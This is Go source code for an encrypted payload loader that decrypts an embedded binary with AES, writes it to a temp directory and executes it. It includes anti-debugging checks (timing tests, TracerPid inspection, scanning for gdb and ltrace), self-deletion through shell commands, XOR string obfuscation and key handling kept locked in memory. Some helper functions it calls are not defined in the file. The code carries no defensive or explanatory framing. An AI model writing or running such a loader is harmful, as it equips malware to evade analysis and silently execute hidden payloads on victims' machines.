package main

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"
	"unsafe"

	_ "embed"
)

//go:embed encrypted_payload.bin
var encryptedPayload []byte

var embeddedPackerKey string

const xorKey = 0x5A

func deobfuscateString(s string) string {
	b := make([]byte, len(s))
	for i := range s {
		b[i] = s[i] ^ xorKey
	}
	return string(b)
}

func memclr(b []byte) {
	for i := range b {
		b[i] = 0
	}
	runtime.KeepAlive(b)
}

func lockMemory(b []byte) func() {
	if len(b) == 0 {
		return func() {}
	}
	ptr := unsafe.Pointer(&b[0])
	size := uintptr(len(b))
	if err := mlock(ptr, size); err != nil {
		return func() {
			memclr(b)
		}
	}
	return func() {
		_ = munlock(ptr, size)
		memclr(b)
	}
}

func adaptiveTimingCheck() {
	const samples = 10
	durs := make([]time.Duration, samples)
	for i := 0; i < samples; i++ {
		t := time.Now()
		time.Sleep(time.Microsecond)
		durs[i] = time.Since(t)
	}
	for i := 1; i < samples; i++ {
		for j := i; j > 0 && durs[j] < durs[j-1]; j-- {
			durs[j], durs[j-1] = durs[j-1], durs[j]
		}
	}
	if durs[samples/2] > 500*time.Microsecond {
		fmt.Println("[Anti-Debug] Timing anomaly")
		selfDestruct()
	}
}

func antiDebugCheck() {
	adaptiveTimingCheck()
	if runtime.GOOS != "windows" {
		if isBeingTraced() || isProcessRunning("gdb") || isProcessRunning("ltrace") {
			fmt.Println("[Anti-Debug] Tracer detected")
			selfDestruct()
		}
	} else {
		windowsAntiDebugCheck()
	}
}

func isProcessRunning(name string) bool {
	if runtime.GOOS == "windows" {
		return false
	}
	entries, err := os.ReadDir("/proc")
	if err != nil {
		return false
	}
	nameLower := strings.ToLower(name)
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		comm, err := os.ReadFile(filepath.Join("/proc", e.Name(), "comm"))
		if err != nil {
			continue
		}
		if strings.Contains(strings.ToLower(string(comm)), nameLower) {
			return true
		}
	}
	return false
}

func isBeingTraced() bool {
	if runtime.GOOS != "linux" {
		return false
	}
	data, err := os.ReadFile("/proc/self/status")
	if err != nil {
		return false
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "TracerPid:") {
			f := strings.Fields(line)
			if len(f) > 1 && f[1] != "0" {
				return true
			}
		}
	}
	return false
}

func selfDestruct() {
	self, err := os.Executable()
	if err != nil {
		os.Exit(1)
	}
	if runtime.GOOS == "windows" {
		_ = exec.Command("cmd", "/c", "ping 127.0.0.1 -n 3 > nul & del /f /q \""+self+"\"").Start()
	} else {
		_ = exec.Command("sh", "-c", "sleep 1; rm -f '"+strings.ReplaceAll(self, "'", "'\\''")+"'").Start()
	}
	os.Exit(1)
}

func unpackPayload(enc []byte, key []byte) ([]byte, error) {
	if len(enc) < 2*aes.BlockSize {
		return nil, fmt.Errorf("invalid payload")
	}
	iv := enc[:aes.BlockSize]
	ct := enc[aes.BlockSize:]
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	if len(ct)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("bad padding")
	}
	pt := make([]byte, len(ct))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ct)
	pad := int(pt[len(pt)-1])
	if pad > aes.BlockSize || pad == 0 {
		return nil, fmt.Errorf("bad padding")
	}
	return pt[:len(pt)-pad], nil
}

func readKeyFromStdin() []byte {
	stat, err := os.Stdin.Stat()
	if err != nil {
		return nil
	}
	if (stat.Mode() & os.ModeCharDevice) != 0 {
		return nil
	}
	raw := make([]byte, 128)
	unlockRaw := lockMemory(raw)
	defer unlockRaw()
	n, _ := os.Stdin.Read(raw)
	if n == 0 {
		return nil
	}
	line := strings.TrimSpace(string(raw[:n]))
	b, err := hex.DecodeString(line)
	if err != nil || len(b) < 16 {
		return nil
	}
	return b
}

func resolveKey() []byte {
	if b := readKeyFromStdin(); b != nil {
		return b
	}
	if embeddedPackerKey != "" {
		if b, err := hex.DecodeString(embeddedPackerKey); err == nil && len(b) >= 16 {
			return b
		}
	}
	return nil
}

func main() {
	antiDebugCheck()

	kb := resolveKey()
	if kb == nil {
		fmt.Fprintln(os.Stderr, "Missing packer key. Pipe it via stdin: echo <hex> | loader")
		os.Exit(1)
	}
	unlockKey := lockMemory(kb)
	defer unlockKey()

	payload, err := unpackPayload(encryptedPayload, kb)
	if err != nil {
		fmt.Println("Unpack failed:", err)
		selfDestruct()
	}

	tmp := filepath.Join(os.TempDir(), "payload.bin")
	if err := os.WriteFile(tmp, payload, 0700); err != nil {
		selfDestruct()
	}

	cmd := exec.Command(tmp)
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	stdin, err := cmd.StdinPipe()
	if err != nil {
		os.Remove(tmp)
		selfDestruct()
	}
	if err := cmd.Start(); err != nil {
		os.Remove(tmp)
		selfDestruct()
	}
	_, _ = stdin.Write([]byte(hex.EncodeToString(kb) + "\n"))
	stdin.Close()

	if err := cmd.Wait(); err != nil {
		os.Remove(tmp)
		selfDestruct()
	}
	os.Remove(tmp)
}
